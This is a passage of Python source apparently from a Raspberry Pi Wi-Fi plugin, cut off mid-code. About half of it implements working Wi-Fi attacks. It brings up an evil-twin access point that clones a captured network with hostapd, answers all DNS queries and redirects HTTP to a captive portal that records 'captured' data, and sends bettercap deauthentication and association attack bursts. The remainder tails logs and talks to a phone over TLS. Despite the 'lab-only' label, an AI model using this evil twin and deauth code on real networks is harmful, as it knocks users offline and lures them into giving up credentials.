        self.HOSTAPD_LOG = os.path.join(twin_dir, "hostapd.log")
        self.HOSTAPD_CONF = os.path.join(twin_dir, "hostapd.conf")
        self.DNSMASQ_CONF = os.path.join(twin_dir, "dnsmasq.conf")
        self.hostapd = self.dnsmasq = None
        self.up = False

    def available(self):
        return bool(self.monif and all(self.system.which(b)
                    for b in ("hostapd", "dnsmasq", "iw", "iptables", "ip")))

    def alive(self):
        return bool(self.up and self.hostapd is not None and self.hostapd.poll() is None)

    def _hostapd_conf(self, ssid_bytes, bssid, channel):
        lines = ["interface=%s" % self.iface, "driver=nl80211",
                 "ssid2=%s" % ssid_bytes.hex(), "utf8_ssid=1", "bssid=%s" % bssid,
                 "hw_mode=%s" % ("a" if channel >= 36 else "g"), "channel=%d" % channel,
                 "auth_algs=1", "wmm_enabled=1", "ieee80211n=1", "ignore_broadcast_ssid=0"]
        return "\n".join(lines) + "\n"

    def _dnsmasq_conf(self):
        lo, hi = TWIN_RANGE
        lines = ["interface=%s" % self.iface, "bind-interfaces", "except-interface=lo",
                 "dhcp-authoritative", "dhcp-range=%s,%s,255.255.255.0,2h" % (lo, hi),
                 "dhcp-option=3,%s" % PORTAL_ADDR, "dhcp-option=6,%s" % PORTAL_ADDR,
                 "address=/#/%s" % PORTAL_ADDR, "no-resolv", "no-hosts", "log-queries",
                 "log-facility=%s" % self.DNS_LOG, "dhcp-leasefile=%s" % self.LEASES]
        return "\n".join(lines) + "\n"

    @staticmethod
    def _write(path, text):
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fp:
            fp.write(text)
        os.replace(tmp, path)

    def start(self, ssid_bytes, bssid, channel):
        """Bring the twin up, or raise RogueError and leave nothing running."""
        ssid_bytes = bytes(ssid_bytes)
        if not (1 <= len(ssid_bytes) <= 32) or not re.fullmatch(r"[0-9a-f]{2}(:[0-9a-f]{2}){5}", bssid) \
                or not (isinstance(channel, int) and not isinstance(channel, bool) and channel_freq(channel)):
            raise RogueError("no_ap")
        try:
            os.makedirs(self.dir, mode=0o755, exist_ok=True)
            for path in (self.LEASES, self.DNS_LOG, self.HOSTAPD_LOG):
                open(path, "w").close()
            self._write(self.HOSTAPD_CONF, self._hostapd_conf(ssid_bytes, bssid, channel))
            self._write(self.DNSMASQ_CONF, self._dnsmasq_conf())
        except OSError:
            raise RogueError("failed")
        s = self.system
        try:
            s.try_run(["iw", "dev", self.iface, "del"])
            if not s.try_run(["iw", "dev", self.monif, "interface", "add", self.iface, "type", "__ap"]):
                raise RogueError("failed")
            # One radio: take the monitor interface off the shared phy so the AP owns
            # the channel. Without this the card keeps leaving the channel and no client
            # can associate. It is put back up on stop.
            s.try_run(["ip", "link", "set", self.monif, "down"])
            s.try_run(["ip", "link", "set", self.iface, "address", bssid])
            if not (s.try_run(["ip", "addr", "flush", "dev", self.iface])
                    and s.try_run(["ip", "addr", "add", TWIN_CIDR, "dev", self.iface])
                    and s.try_run(["ip", "link", "set", self.iface, "up"])):
                raise RogueError("failed")
            self.hostapd = s.spawn(["hostapd", "-f", self.HOSTAPD_LOG, self.HOSTAPD_CONF])
            if self.settle:
                time.sleep(self.settle)
            if self.hostapd.poll() is not None:
                # hostapd gave up at once; its log says why (busy channel, bad param…).
                raise RogueError("failed")
            self.dnsmasq = s.spawn(["dnsmasq", "--keep-in-foreground", "--conf-file=" + self.DNSMASQ_CONF])
            self._nat_up()
            self.portal.start()
            self.up = True
            log.info("[gotchidock] evil twin up on %s", self.iface)
        except RogueError:
            self.stop()
            raise
        except (OSError, subprocess.SubprocessError):
            self.stop()
            raise RogueError("failed")

    def _nat_up(self):
        s = self.system
        s.try_run(["iptables", "-t", "nat", "-N", TWIN_NAT_CHAIN])
        s.try_run(["iptables", "-t", "nat", "-F", TWIN_NAT_CHAIN])
        s.try_run(["iptables", "-t", "nat", "-A", TWIN_NAT_CHAIN, "-p", "tcp", "--dport", "80",
                   "-j", "DNAT", "--to-destination", "%s:80" % PORTAL_ADDR])
        if not s.try_run(["iptables", "-t", "nat", "-C", "PREROUTING", "-i", self.iface, "-j", TWIN_NAT_CHAIN]):
            s.try_run(["iptables", "-t", "nat", "-A", "PREROUTING", "-i", self.iface, "-j", TWIN_NAT_CHAIN])

    def _nat_down(self):
        s = self.system
        s.try_run(["iptables", "-t", "nat", "-D", "PREROUTING", "-i", self.iface, "-j", TWIN_NAT_CHAIN])
        s.try_run(["iptables", "-t", "nat", "-F", TWIN_NAT_CHAIN])
        s.try_run(["iptables", "-t", "nat", "-X", TWIN_NAT_CHAIN])

    def stop(self):
        """Tear everything down, best effort, whatever came up."""
        self.portal.stop()
        for proc in (self.dnsmasq, self.hostapd):
            if proc is None:
                continue
            try:
                proc.terminate()
                proc.wait(timeout=4)
            except (OSError, subprocess.SubprocessError):
                try:
                    proc.kill()
                except OSError:
                    pass
        self.dnsmasq = self.hostapd = None
        self._nat_down()
        self.system.try_run(["ip", "addr", "flush", "dev", self.iface])
        self.system.try_run(["ip", "link", "set", self.iface, "down"])
        self.system.try_run(["iw", "dev", self.iface, "del"])
        # Give the radio back to the monitor interface for bettercap.
        self.system.try_run(["ip", "link", "set", self.monif, "up"])
        self.up = False

    def _clients(self):
        found, cur = [], None
        for line in self.system.output(["iw", "dev", self.iface, "station", "dump"]).splitlines():
            m = self.STATION.search(line.strip())
            if m:
                mac = m.group(1).replace(":", "").lower()
                cur = {"id": hashlib.sha256(mac.encode()).hexdigest()[:16], "rssi": None}
                found.append(cur)
                if len(found) >= TWIN_CLIENT_MAX:
                    break
            elif cur is not None and line.strip().startswith("signal:"):
                sm = re.search(r"(-?\d+)", line)
                if sm:
                    cur["rssi"] = max(-128, min(0, int(sm.group(1))))
        return found

    def _leases(self):
        found = []
        for line in self.system.tail_text(self.LEASES).splitlines():
            parts = line.split()
            if len(parts) < 3:
                continue
            mac = parts[1].replace(":", "").lower()
            if not re.fullmatch(r"[0-9a-f]{12}", mac):
                continue
            name = parts[3] if len(parts) > 3 and parts[3] != "*" else ""
            found.append({"id": hashlib.sha256(mac.encode()).hexdigest()[:16],
                          "ip": clean(parts[2], 45), "name": clean(name, 63)})
            if len(found) >= TWIN_CLIENT_MAX:
                break
        return found

    def _queries(self):
        names, seen = [], set()
        for line in reversed(self.system.tail_text(self.DNS_LOG).splitlines()):
            m = self.QUERY.search(line)
            if not m:
                continue
            name = clean(m.group(1), 80)
            if name and name not in seen:
                seen.add(name)
                names.append(name)
                if len(names) >= TWIN_QUERY_MAX:
                    break
        return names

    def diagnostics(self):
        return {"clients": self._clients(), "leases": self._leases(),
                "queries": self._queries(), "captured": self.portal.snapshot()}


class RogueController:
    """Lab-only Wi-Fi actions, driven through bettercap's local API."""

    MIN_INTERVAL = 0.5
    STATUS_TTL = 1.0
    STOP_TIMEOUT = 12
    SCAN_LIMIT = 64
    ATTACKS = {"deauth": "wifi.deauth %s", "assoc": "wifi.assoc %s"}
    ATTACK_PARAMS = {
        "deauth": ("set wifi.deauth.open true", "set wifi.deauth.acquired true"),
        "assoc": ("set wifi.assoc.open true", "set wifi.assoc.acquired true"),
    }
    ID = re.compile(r"[0-9a-f]{16}")

    def __init__(self, captures, bettercap=None, clock=time.monotonic, twin=None):
        self.captures, self.bettercap, self.clock = captures, bettercap, clock
        self.twin = twin
        self.lock = threading.Lock()
        self.active, self.item, self.encrypted = False, None, False
        self.portal, self.twin_on = False, False
        self.started_wifi, self.original_channels = False, None
        self.last_action = -1e9
        self.status_cache, self.status_at, self.status_key = None, -1e9, None
        self.target_cache = {}

    def _wifi_locked(self, timeout=2):
        if self.bettercap is None:
            return None
        try:
            modules = self.bettercap.modules(timeout=timeout)
        except BettercapError:
            return None
        wifi, running = None, {}
        for module in modules:
            if not isinstance(module, dict) or not isinstance(module.get("name"), str):
                continue
            name = module["name"]
            running[name] = module.get("running") is True
            if name == "wifi":
                state = module.get("state") if isinstance(module.get("state"), dict) else {}
                channels = state.get("channels")
                if not isinstance(channels, list) or not all(
                        isinstance(c, int) and not isinstance(c, bool) and c > 0 for c in channels):
                    channels = []
                wifi = {"running": module.get("running") is True, "channels": channels[:64]}
        if wifi is None:
            return None
        # The evil-twin portal needs both the DNS spoofer and the HTTP server.
        wifi["portal"] = "dns.spoof" in running and "http.server" in running
        wifi["portal_on"] = running.get("dns.spoof", False) and running.get("http.server", False)
        return wifi

    def _aps_locked(self, timeout=2):
        if self.bettercap is None:
            return None
        try:
            data = self.bettercap.wifi(timeout=timeout)
        except BettercapError:
            return None
        aps = data.get("aps") if isinstance(data, dict) else None
        return aps if isinstance(aps, list) else None

    @staticmethod
    def _station(c):
        """A client, as an opaque id plus signal and vendor. The MAC never leaves the Pi."""
        if not isinstance(c, dict):
            return None
        mac = c.get("mac")
        if not isinstance(mac, str):
            return None
        hexmac = mac.replace(":", "").lower()
        if not re.fullmatch(r"[0-9a-f]{12}", hexmac):
            return None
        rssi = c.get("rssi")
        if isinstance(rssi, int) and not isinstance(rssi, bool):
            rssi = max(-128, min(0, rssi))
        else:
            rssi = None
        vendor = c.get("vendor")
        return {"id": hashlib.sha256(hexmac.encode()).hexdigest()[:16], "rssi": rssi,
                "vendor": clean(vendor, 40) if isinstance(vendor, str) else ""}

    @staticmethod
    def _ap_entry(ap):
        if not isinstance(ap, dict):
            return None
        raw = ap.get("mac")
        if not isinstance(raw, str):
            return None
        mac = raw.replace(":", "").lower()
        if not valid_bssid_hex(mac):
            return None
        channel = ap.get("channel")
        if not isinstance(channel, int) or isinstance(channel, bool) or not 1 <= channel <= 253:
            channel = freq_channel(ap.get("frequency"))
        if not 1 <= channel <= 253:
            return None
        rssi = ap.get("rssi")
        if not isinstance(rssi, int) or isinstance(rssi, bool):
            return None
        rssi = max(-128, min(0, rssi))
        clients = ap.get("clients")
        count = min(999, len(clients)) if isinstance(clients, list) else 0
        encryption = ap.get("encryption")
        secure = isinstance(encryption, str) and encryption.strip().upper() not in ("", "OPEN")
        return mac, channel, rssi, count, secure, ap.get("handshake") is True

    def _scan_locked(self):
        wifi = self._wifi_locked(timeout=2)
        aps = self._aps_locked(timeout=2)
        if wifi is None or aps is None:
            return {"available": False, "running": False, "channels": [], "aps": []}
        found, seen = [], set()
        for ap in aps[:256]:
            entry = self._ap_entry(ap)
            if entry is None:
                continue
            mac, channel, rssi, count, secure, handshake = entry
            ident = hashlib.sha256(mac.encode()).hexdigest()[:16]
            if ident in seen:
                continue
            seen.add(ident)
            hostname = ap.get("hostname")
            name = clean(hostname if isinstance(hostname, str) else "", 80)
            stations = []
            clients = ap.get("clients")
            if isinstance(clients, list):
                for c in clients[:128]:
                    station = self._station(c)
                    if station is not None:
                        stations.append(station)
                    if len(stations) >= 64:
                        break
            found.append({"id": ident, "name": name, "channel": channel, "rssi": rssi,
                          "clients": count, "secure": secure, "handshake": handshake,
                          "stations": stations})
        found.sort(key=lambda a: a["rssi"], reverse=True)
        return {"available": True, "running": wifi["running"], "channels": list(wifi["channels"]),
                "aps": found[:self.SCAN_LIMIT]}

    def _target_locked(self, item):
        if not isinstance(item, str) or not self.ID.fullmatch(item):
            return None
        name = self.captures.scan().get(item)
        if name is None:
            return None
        cached = self.target_cache.get(item)
        if cached is not None and cached[0] == name:
            bssid = cached[1]
        else:
            try:
                data = self._read_capture(name)
            except RogueError:
                return None
            bssid = rogue_target(name, data)
            if len(self.target_cache) >= 64:
                self.target_cache.clear()
            self.target_cache[item] = (name, bssid)
        if bssid is None:
            return None
        aps = self._aps_locked(timeout=2)
        if aps is None:
            return None
        for ap in aps[:512]:
            if isinstance(ap, dict) and str(ap.get("mac", "")).lower() == bssid:
                entry = self._ap_entry(ap)
                if entry is None:
                    break
                _, channel, rssi, count, _, handshake = entry
                return {"visible": True, "rssi": rssi, "channel": channel,
                        "clients": count, "handshake": handshake}
        return {"visible": False, "rssi": None, "channel": None, "clients": 0, "handshake": False}

    def _run_locked(self, command, timeout=4):
        self.bettercap.run(command, timeout=timeout)

    def _clear_locked(self):
        self.active, self.item, self.encrypted = False, None, False
        self.portal, self.twin_on = False, False
        self.started_wifi, self.original_channels = False, None

    def _status_locked(self, force=False, item=None):
        now = self.clock()
        target_item = self.item if self.active else item
        if not isinstance(target_item, str) or not self.ID.fullmatch(target_item):
            target_item = None
        key = target_item
        if not force and self.status_cache is not None and self.status_key == key and now - self.status_at < self.STATUS_TTL:
            cached = self.status_cache
            return {**cached, "channels": list(cached["channels"]),
                    "target": dict(cached["target"]) if cached["target"] is not None else None}
        portal_avail = self.twin.available() if self.twin is not None else False
        wifi = self._wifi_locked(timeout=2)
        if wifi is None:
            result = {"active": self.active, "item": self.item if self.active else None,
                      "available": False, "encrypted": self.active and self.encrypted,
                      "portal": False, "portal_available": portal_avail,
                      "channels": [], "target": None}
        else:
            if self.twin_on and self.twin is not None and not self.twin.alive():
                self.twin.stop()
                self._clear_locked()
                target_item = item if isinstance(item, str) and self.ID.fullmatch(item) else None
            elif self.active and not self.twin_on and not wifi["running"]:
                self._clear_locked()
                target_item = item if isinstance(item, str) and self.ID.fullmatch(item) else None
            target = self._target_locked(target_item) if target_item else None
            if self.twin is None:
                portal_avail = wifi["portal"]
            live = self.twin.alive() if (self.twin_on and self.twin is not None) else wifi["portal_on"]
            result = {"active": self.active, "item": self.item if self.active else None,
                      "available": True, "encrypted": self.active and self.encrypted,
                      "portal": self.active and self.portal and live,
                      "portal_available": portal_avail,
                      "channels": list(wifi["channels"]), "target": target}
            if self.active and self.twin_on and self.twin is not None:
                result["twin"] = True
                result.update(self.twin.diagnostics())
        self.status_cache, self.status_at, self.status_key = result, now, key
        return {**result, "channels": list(result["channels"]),
                "target": dict(result["target"]) if result["target"] is not None else None}

    def status(self, item=None):
        if item is not None and (not isinstance(item, str) or not self.ID.fullmatch(item)):
            raise RogueError("bad_request")
        with self.lock:
            return self._status_locked(item=item)

    def scan(self):
        with self.lock:
            return self._scan_locked()

    def channel(self, channel):
        if (isinstance(channel, bool) or not isinstance(channel, int) or channel < 0 or channel > 253
                or (channel != 0 and channel_freq(channel) == 0)):
            raise RogueError("bad_request")
        with self.lock:
            if self.bettercap is None:
                raise RogueError("unavailable")
            wifi = self._wifi_locked(timeout=3)
            if wifi is None or not wifi["running"]:
                raise RogueError("unavailable")
            if self.active:
                raise RogueError("busy")
            self._rate_locked()
            command = "wifi.recon.channel clear" if channel == 0 else "wifi.recon.channel %d" % channel
            try:
                self._run_locked(command)
            except BettercapError:
                raise RogueError("failed")
            self.status_cache = None
            return self._scan_locked()

    def _restore_locked(self, started_wifi, channels, timeout):
        """Best effort: stop the portal and AP, then put recon back as it was."""
        if self.twin_on and self.twin is not None:
            self.twin.stop()
            self.twin_on = False
        elif self.portal:
            self._portal_down_locked()
        wifi = self._wifi_locked(timeout=3)
        if wifi is None:
            return False
        ok, running = True, wifi["running"]
        if running and channels is not None:
            command = ("wifi.recon.channel " + ",".join(str(c) for c in channels)
                       if channels else "wifi.recon.channel clear")
            try:
                self._run_locked(command)
            except BettercapError:
                ok = False
        if running:
            try:
                self._run_locked("wifi.recon off", timeout=timeout)
            except BettercapError:
                ok = False
        if not started_wifi:
            try:
                self._run_locked("wifi.recon on")
            except BettercapError:
                ok = False
        return ok

    def _read_capture(self, name):
        try:
            with self.captures.open(name) as fp:
                return fp.read(ROGUE_READ)
        except OSError:
            raise RogueError("failed")

    def _rate_locked(self):
        now = self.clock()
        if now - self.last_action < self.MIN_INTERVAL:
            raise RogueError("busy")
        self.last_action = now

    def _portal_up_locked(self):
        """Best effort: clone traffic to a captive portal with a DNS spoof.

        The lite bettercap only beacons, so this does not bridge real clients;
        it brings up the same modules a full evil twin would and shows whether
        they came up. No password is ever recovered: none is sent to anyone."""
        try:
            self._run_locked("set http.server.path %s" % PORTAL_DIR)
            self._run_locked("set http.server.address %s" % PORTAL_ADDR)
            self._run_locked("http.server on")
            self._run_locked("set dns.spoof.all true")
            self._run_locked("set dns.spoof.address %s" % PORTAL_ADDR)
            self._run_locked("net.recon on")
            self._run_locked("dns.spoof on")
        except BettercapError:
            return False
        return True

    def _portal_down_locked(self):
        for command in ("dns.spoof off", "net.recon off", "http.server off"):
            try:
                self._run_locked(command)
            except BettercapError:
                pass

    def start(self, item, confirm=False, encrypted=False, portal=False):
        if (confirm is not True or not isinstance(item, str) or not self.ID.fullmatch(item)
                or not isinstance(encrypted, bool) or not isinstance(portal, bool)):
            raise RogueError("bad_request")
        with self.lock:
            if self.bettercap is None:
                raise RogueError("unavailable")
            name = self.captures.scan().get(item)
            if name is None:
                raise RogueError("not_found")
            self._rate_locked()
            wifi = self._wifi_locked(timeout=3)
            if wifi is None:
                self._clear_locked()
                raise RogueError("unavailable")
            if self.active and wifi["running"]:
                raise RogueError("busy")
            if portal:
                if self.twin is not None:
                    if not self.twin.available():
                        raise RogueError("no_portal")
                elif not wifi["portal"]:
                    raise RogueError("no_portal")
            self._clear_locked()
            data = self._read_capture(name)
            info = rogue_ap_info(name, data)
            if info is None:
                raise RogueError("no_ap")
            channels = list(wifi["channels"])
            started_wifi = not wifi["running"]
            # The real evil twin: hostapd serves the AP on the one radio, so bettercap
            # recon is stopped to free the card; the twin takes the monitor interface
            # off the phy itself. No cloned beacon, no encryption flag.
            if portal and self.twin is not None:
                try:
                    if wifi["running"]:
                        self._run_locked("wifi.recon off", timeout=self.STOP_TIMEOUT)
                except BettercapError:
                    self._clear_locked()
                    self.status_cache = None
                    raise RogueError("failed")
                try:
                    self.twin.start(info["ssid"].encode("utf-8", "replace"), info["bssid"], info["channel"])
                except RogueError:
                    if wifi["running"]:
                        try:
                            self._run_locked("wifi.recon on")
                        except BettercapError:
                            pass
                    self._clear_locked()
                    self.status_cache = None
                    raise
                self.active, self.item, self.encrypted = True, item, False
                self.portal, self.twin_on = True, True
                # If recon was running, it must be turned back on at stop.
                self.started_wifi, self.original_channels = not wifi["running"], channels
                self.status_cache = None
                log.info("[gotchidock] evil twin started")
                return self._status_locked(force=True, item=item)
            ssid = rogue_value(info["ssid"])
            if ssid is None:
                raise RogueError("no_ap")
            try:
                if started_wifi:
                    self._run_locked("wifi.recon on")
                self._run_locked("wifi.recon.channel %d" % info["channel"])
                self._run_locked("set wifi.ap.ssid %s" % ssid)
                self._run_locked("set wifi.ap.bssid %s" % info["bssid"])
                self._run_locked("set wifi.ap.channel %d" % info["channel"])
                self._run_locked("set wifi.ap.encryption %s" % ("true" if encrypted else "false"))
                self._run_locked("wifi.ap")
            except BettercapError:
                self._restore_locked(started_wifi, channels, self.STOP_TIMEOUT)
                self._clear_locked()
                self.status_cache = None
                raise RogueError("failed")
            self.active, self.item, self.encrypted = True, item, encrypted
            self.started_wifi, self.original_channels = started_wifi, channels
            if portal:
                self.portal = self._portal_up_locked()
            self.status_cache = None
            log.info("[gotchidock] evil twin started" if self.portal else "[gotchidock] rogue AP started")
            return self._status_locked(force=True, item=item)

    def attack(self, item, action, confirm=False):
        """Send a bounded bettercap attack burst for a captured access point."""
        if (confirm is not True or not isinstance(item, str) or not self.ID.fullmatch(item)
                or not isinstance(action, str) or action not in self.ATTACKS):
            raise RogueError("bad_request")
        with self.lock:
            if self.bettercap is None:
                raise RogueError("unavailable")
            name = self.captures.scan().get(item)
            if name is None:
                raise RogueError("not_found")
            self._rate_locked()
            wifi = self._wifi_locked(timeout=3)
            if wifi is None or not wifi["running"]:
                self._clear_locked()
                raise RogueError("unavailable")
            if self.active:
                raise RogueError("busy")
            target = rogue_target(name)
            if target is None:
                target = rogue_target(name, self._read_capture(name))
            if target is None:
                raise RogueError("no_target")
            command = self.ATTACKS[action] % target
            try:
                for setup in self.ATTACK_PARAMS[action]:
                    self._run_locked(setup)
            except BettercapError:
                raise RogueError("failed")
            try:
                self._run_locked(command, timeout=8)
            except BettercapError as e:
                raise RogueError("no_target" if e.reason == "command" else "failed")
            self.status_cache = None
            log.info("[gotchidock] rogue %s sent", action)
            return self._status_locked(force=True)

    def _stop_locked(self, raise_errors):
        if self.twin_on and self.twin is not None:
            self.twin.stop()
            self.twin_on, self.portal = False, False
        wifi = self._wifi_locked(timeout=3)
        if wifi is None or not self._restore_locked(self.started_wifi, self.original_channels, self.STOP_TIMEOUT):
            if raise_errors:
                raise RogueError("failed")
            return False
        self._clear_locked()
        self.status_cache = None
        return True

    def stop(self):
        with self.lock:
            if not self.active:
                return self._status_locked()
            if self.bettercap is None:
                self._clear_locked()
                self.status_cache = None
                return self._status_locked(force=True)
            if not self._stop_locked(raise_errors=True):
                return self._status_locked(force=True)
            log.info("[gotchidock] rogue AP stopped")
            return self._status_locked(force=True)

    def released(self):
        """Stop transmitting when the phone's session ends."""
        with self.lock:
            if not self.active:
                return
            try:
                self._stop_locked(raise_errors=False)
            except Exception:
                log.warning("[gotchidock] rogue AP stop failed")
            self._clear_locked()
            self.status_cache = None


def show_position(ui, fix, shown):
    """Fill the coordinates that the stock gps plugin draws, if it is there. Returns True while they are ours.

    That plugin waits for a receiver on the Pi, and only refreshes its lines after a capture.
    """
    if ui.get("latitude") is None or not (fix or shown):
        return False
    ui.set("latitude", "%.4f " % fix["lat"] if fix else "-")
    ui.set("longitude", "%.4f " % fix["lon"] if fix else "-")
    ui.set("altitude", "%.1fm " % fix["alt"] if fix and fix["alt"] is not None else "-")
    return bool(fix)


class FileTail:
    """Follows a file across rotation. The cursor is `inode:offset`."""

    START = 256 * 1024
    STEP = 32 * 1024
    BEHIND = 512 * 1024

    def __init__(self, path, cursor):
        self.path, self.fp, self.inode = path, None, 0
        self.pos, self.rest, self.skipping = 0, b"", False
        self.gap = False
        self.open(cursor)

    def open(self, cursor=None, start=None):
        try:
            fp = open(self.path, "rb")
        except OSError:
            return False
        st = os.fstat(fp.fileno())
        self.close()
        self.fp, self.inode, self.rest = fp, st.st_ino, b""
        m = re.fullmatch(r"(\d{1,20}):(\d{1,15})", cursor) if isinstance(cursor, str) else None
        if start is not None:
            self.pos = start
        elif m and int(m[1]) == st.st_ino and int(m[2]) <= st.st_size:
            self.pos = int(m[2])
        else:
            self.gap = cursor is not None
            self.pos = max(0, st.st_size - self.START)
            self.skipping = self.pos > 0
        return True

    def poll(self):
        """Returns (lines, lost)."""
        lost = 0
        if self.fp is None and not self.open(start=0):
            return [], 0
        size = os.fstat(self.fp.fileno()).st_size
        if size < self.pos:  # truncated in place
            self.pos, self.rest, self.gap = 0, b"", True
        if size - self.pos > self.BEHIND:
            target = size - self.STEP
            self.fp.seek(self.pos)
            left = target - self.pos
            while left > 0:
                block = self.fp.read(min(left, 1 << 18))
                if not block:
                    break
                lost += block.count(b"\n")
                left -= len(block)
            self.pos, self.rest, self.skipping = target, b"", True
        self.fp.seek(self.pos)
        block = self.fp.read(self.STEP)
        self.pos += len(block)
        data = self.rest + block
        if not block:
            self.reopen_if_rotated()
            return [], lost
        *lines, self.rest = data.split(b"\n")
        if self.skipping and lines:
            lines, self.skipping = lines[1:], False
        if len(self.rest) > self.STEP:
            lines.append(self.rest)
            self.rest = b""
        return [clean(x.decode("utf-8", "replace")) for x in lines], lost

    def reopen_if_rotated(self):
        try:
            if os.stat(self.path).st_ino != self.inode:
                self.open(start=0)
        except OSError:
            pass

    @property
    def cursor(self):
        return "%d:%d" % (self.inode, self.pos - len(self.rest))

    def close(self):
        if self.fp:
            self.fp.close()
            self.fp = None


class JournalTail:
    """Follows this boot's journal through journalctl."""

    LEVELS = ("CRITICAL", "CRITICAL", "CRITICAL", "ERROR", "WARNING", "INFO", "INFO", "DEBUG")
    COMMAND = ("journalctl", "-b", "-f", "-q", "-o", "json", "--no-pager",
               "--output-fields=MESSAGE,PRIORITY,SYSLOG_IDENTIFIER")

    def __init__(self, cursor, full=False):
        valid = isinstance(cursor, str) and re.fullmatch(r"[A-Za-z0-9=;_-]{1,300}", cursor)
        self.cursor, self.gap = cursor if valid else None, cursor is not None and not valid
        where = ("--after-cursor=" + cursor,) if valid else ("-n", "all" if full else "1000")
        self.proc = subprocess.Popen(self.COMMAND + where, stdin=subprocess.DEVNULL,
                                     stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        os.set_blocking(self.proc.stdout.fileno(), False)
        self.rest = b""

    def poll(self):
        # The pipe holds back journalctl, so nothing is lost here.
        try:
            block = os.read(self.proc.stdout.fileno(), 64 * 1024)
        except BlockingIOError:
            return [], 0
        *rows, self.rest = (self.rest + block).split(b"\n")
        if len(self.rest) > 1 << 20:
            self.rest = b""
        lines = []
        for row in rows:
            try:
                d = json.loads(row)
                msg = d.get("MESSAGE") or ""
                if isinstance(msg, list):
                    msg = bytes(msg).decode("utf-8", "replace")
                when = time.strftime("%Y-%m-%d %H:%M:%S",
                                     time.localtime(int(d["__REALTIME_TIMESTAMP"]) / 1e6))
                level = self.LEVELS[int(d.get("PRIORITY", 6)) & 7]
                self.cursor = d["__CURSOR"]
            except (ValueError, KeyError, TypeError):
                continue
            who = clean(d.get("SYSLOG_IDENTIFIER") or "kernel", 40)
            for part in str(msg).split("\n")[:50]:
                lines.append(clean("[%s] [%s] %s: %s" % (when, level, who, part)))
        return lines, 0

    def close(self):
        self.proc.terminate()
        self.proc.stdout.close()
        try:
            self.proc.wait(2)
        except subprocess.TimeoutExpired:
            self.proc.kill()
            self.proc.wait()


# ---------------------------------------------------------------- transport

def tls_context():
    """The phone's certificate is checked by its hash, never by its dates."""
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.minimum_version = ssl.TLSVersion.TLSv1_3
    return ctx


class Channel:
    """Non-blocking JSON lines over TLS, used from a single thread."""

    HANDSHAKE = 20

    def __init__(self, sock):
        sock.settimeout(self.HANDSHAKE)
        sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.sock = tls_context().wrap_socket(sock, do_handshake_on_connect=False)
        # The socket timeout restarts with every byte. This limit covers the whole handshake.
        limit = threading.Timer(self.HANDSHAKE, self._abort)
        limit.daemon = True
        limit.start()
        try:
            self.sock.do_handshake()
        except BaseException:
            self.close()
            raise
        finally:
            limit.cancel()
        self.cert_hash = hashlib.sha256(self.sock.getpeercert(True)).digest()
        self.sock.setblocking(False)
        self.inbuf, self.out = bytearray(), bytearray()
        self.heard = time.monotonic()

    def _abort(self):
        try:
            socket.socket.shutdown(self.sock, socket.SHUT_RDWR)
        except OSError:
            pass

    def send(self, **msg):
        self.out += json.dumps(msg, separators=(",", ":"), allow_nan=False).encode() + b"\n"

    @property
    def backlog(self):
        return len(self.out)

    def pump(self, wait):
        """Move bytes both ways and return the messages received."""
        if len(self.out) > MAX_OUT:
            raise Closed("the phone reads too slowly")
        self._write()
        if not self.sock.pending():
            select.select([self.sock], [self.sock] if self.out else [], [], wait)
        self._write()
        messages = []
        try:
            block = self.sock.recv(16384)
            if not block:
                raise Closed("closed by the phone")
            self.inbuf += block
        except (ssl.SSLWantReadError, ssl.SSLWantWriteError):
            pass
        while True:
            end = self.inbuf.find(b"\n")
            if end < 0:
                break
            line = bytes(self.inbuf[:end])
            del self.inbuf[:end + 1]
            if len(line) > MAX_LINE:
                raise Closed("message too long")
            messages.append(decode(line))
        if len(self.inbuf) > MAX_LINE:
            raise Closed("message too long")
        now = time.monotonic()
        if messages:
            self.heard = now
        elif now - self.heard > SILENCE:
            raise Closed("the phone went silent")
        return messages

    def _write(self):
        while self.out:
            try:
                n = self.sock.send(self.out[:16384])
            except (ssl.SSLWantReadError, ssl.SSLWantWriteError):
                return
            del self.out[:n]

    def flush(self, limit=5):
        end = time.monotonic() + limit
        while self.out and time.monotonic() < end:
            self._write()
            if self.out:
                select.select([], [self.sock], [], 0.2)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def gateway(iface, root="/proc/net"):
    """The phone's address on a tethered interface, or None."""
    try:
        with open(root + "/route") as fp:
            for line in list(fp)[1:]:
                f = line.split()
                if len(f) > 3 and f[0] == iface and int(f[3], 16) & 2 and int(f[2], 16):
                    return socket.inet_ntoa(struct.pack("<L", int(f[2], 16)))
        # Network managers may be told not to add a route. The phone is then the only neighbour.
        with open(root + "/arp") as fp:
            peers = [f[0] for f in (x.split() for x in list(fp)[1:])
                     if len(f) > 5 and f[5] == iface and int(f[2], 16) & 2]
        return peers[0] if len(peers) == 1 else None
    except (OSError, ValueError):
        return None


class Link:
    """Finds the phone, keeps one session with it, and serves its requests."""

    MAX_DELAY, MAX_DELAY_UNPAIRED, STABLE = 30, 8, 20

    def __init__(self, state, source, role="plugin", hosts=(), port=PORT, listen=False,
                 interfaces=("usb0", "bnep0"), allow_pair=False):
        self.state, self.source, self.role = state, source, role
        self.hosts, self.port, self.listen = [hosts] if isinstance(hosts, str) else list(hosts), port, listen
        self.interfaces, self.allow_pair = interfaces, allow_pair
        self.gate = PairingGate()
        self.stop = threading.Event()
        self.incoming = queue.Queue(1)
        self.connected = False
        self.threads = []

    def start(self):
        self.threads = [threading.Thread(target=self.run, name="gotchidock", daemon=True)]
        if self.listen:
            self.threads.append(threading.Thread(target=self.accept, name="gotchidock-listen",
                                                 daemon=True))
        for t in self.threads:
            t.start()

    def close(self):
        self.stop.set()

    def targets(self):
        found = [gateway(i) for i in self.interfaces]
        return list(dict.fromkeys([h for h in found if h] + self.hosts))

    def accept(self):
        with socket.create_server(("", self.port), backlog=2) as srv:
            srv.settimeout(1)
            while not self.stop.is_set():
                try:
                    sock, _ = srv.accept()
                except socket.timeout:
                    continue
                except OSError:
                    self.stop.wait(1)
                    continue
                try:
                    if self.connected:
                        raise queue.Full
                    self.incoming.put_nowait(sock)
                except queue.Full:
                    sock.close()

    def run(self):
        delay, last = 1, None
        while not self.stop.is_set():
            ok = False
            for sock in self.sockets():
                began = time.monotonic()
                try:
                    ok = self.session(sock) or ok
                    reason = "ended"
